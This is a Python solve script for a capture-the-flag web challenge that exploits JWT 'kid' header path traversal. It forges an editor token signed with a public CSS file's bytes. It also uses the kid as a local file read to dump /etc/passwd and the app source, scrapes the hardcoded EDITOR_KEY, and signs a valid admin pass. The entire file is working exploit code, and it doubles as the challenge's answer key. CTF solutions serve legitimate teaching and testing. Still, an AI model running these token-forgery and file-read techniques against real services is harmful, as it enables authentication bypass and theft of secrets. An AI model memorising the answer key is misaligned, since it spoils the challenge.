#!/usr/bin/env python3
"""Solve script for You Are Kidding Me — JWT `kid` path traversal -> auth bypass.

Demonstrates BOTH intended routes to a forged `role: editor` pass:

  Route A — key signing via a known public file (no disclosure needed):
            fetch /static/style.css, sign with its exact bytes, and set kid to
            traverse out of keys/ back to that asset.

  Route B — LFI via the kid header: send a pass with a bad signature so the
            prototype "pass inspector" dumps the file kid loaded. The inspector
            withholds keys/*.key itself, so read ../app.py instead (and, for
            show, /etc/passwd), scrape the baked-in EDITOR_KEY out of the
            source, then sign a legitimately-valid editor pass.

Usage:
    python3 solve.py [BASE_URL]          # default http://localhost:8016
    python3 solve.py --route a           # run only route A
    python3 solve.py --route b           # run only route B
"""
import argparse
import base64
import hashlib
import hmac
import html
import json
import re
import sys
import urllib.request

DEFAULT_BASE = "http://localhost:8016"


def b64u(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def make_jwt(payload: dict, key: bytes, kid: str) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64u(json.dumps(header, separators=(",", ":")).encode())
        + b"."
        + b64u(json.dumps(payload, separators=(",", ":")).encode())
    )
    sig = hmac.new(key, signing_input, hashlib.sha256).digest()
    return (signing_input + b"." + b64u(sig)).decode()


def http_get(url: str, token: str | None = None) -> str:
    req = urllib.request.Request(url)
    if token:
        req.add_header("Cookie", "token=" + token)
    try:
        with urllib.request.urlopen(req) as resp:
            return resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e: 
        return e.read().decode(errors="replace")


def extract_flag(html_text: str) -> str | None:
    m = re.search(r'<span class="flag">(.*?)</span>', html_text, re.S)
    if m:
        return html.unescape(m.group(1)).strip()
    m = re.search(r"[A-Za-z][A-Za-z0-9_]*\{[^}\s][^}]*\}", html_text)
    return m.group(0) if m else None


def route_a(base: str) -> str | None:
    print("[A] fetching public asset /static/style.css for its bytes ...")
    key = urllib.request.urlopen(base + "/static/style.css").read()
    print(f"[A] got {len(key)} bytes; forging editor pass "
          f"(kid=../static/style.css) ...")
    token = make_jwt({"sub": "scoop", "role": "editor"}, key,
                     "../static/style.css")
    print(f"[A] forged JWT: {token}")
    print(f"[A] test it:    curl -b 'token={token}' {base}/admin")
    flag = extract_flag(http_get(base + "/admin", token))
    print(f"[A] flag: {flag}" if flag else "[A] FAILED — no flag")
    return flag


def lfi_read(base: str, path: str) -> str | None:
    probe = make_jwt({"x": 1}, b"junk-not-the-real-key", path)
    body = http_get(base + "/admin", probe)
    m = re.search(r'<pre id="disclosed"[^>]*>(.*?)</pre>', body, re.S)
    return html.unescape(m.group(1)) if m else None


def route_b(base: str) -> str | None:
    print("[B] proving arbitrary file read via kid LFI ...")
    passwd = lfi_read(base, "../../../../../../../../etc/passwd")
    if passwd:
        print("    /etc/passwd[0]: " + passwd.splitlines()[0])

    for dodge in ("editor.key", "./editor.key", "../keys/editor.key"):
        print(f"    kid={dodge!r} withheld:", lfi_read(base, dodge) is None)

    print("[B] reading ../app.py via kid LFI for the baked-in key ...")
    src = lfi_read(base, "../app.py")
    if not src:
        print("[B] FAILED — pass inspector did not disclose ../app.py")
        return None
    m = re.search(r"""EDITOR_KEY\s*=\s*b['"]([^'"]+)['"]""", src)
    if not m:
        print("[B] FAILED — no EDITOR_KEY in the disclosed source")
        return None
    key = m.group(1).encode()
    print(f"[B] recovered editor key={key!r}; forging editor pass "
          f"(kid=editor.key) ...")
    token = make_jwt({"sub": "scoop", "role": "editor"}, key, "editor.key")
    print(f"[B] forged JWT: {token}")
    print(f"[B] test it:    curl -b 'token={token}' {base}/admin")
    flag = extract_flag(http_get(base + "/admin", token))
    print(f"[B] flag: {flag}" if flag else "[B] FAILED — no flag")
    return flag


def main() -> int:
    parser = argparse.ArgumentParser(description="Solve CHROME HORIZON JWT kid traversal.")
    parser.add_argument("base", nargs="?", default=DEFAULT_BASE,
                        help=f"target base URL (default {DEFAULT_BASE})")
    parser.add_argument("--route", choices=["a", "b", "both"], default="both",
                        help="which route to run (default both)")
    args = parser.parse_args()
    base = args.base.rstrip("/")

    flag = None
    if args.route in ("a", "both"):
        flag = route_a(base) or flag
    if args.route in ("b", "both"):
        flag = route_b(base) or flag

    if not flag:
        print("No flag recovered.", file=sys.stderr)
        return 1
    print(f"\nFLAG: {flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
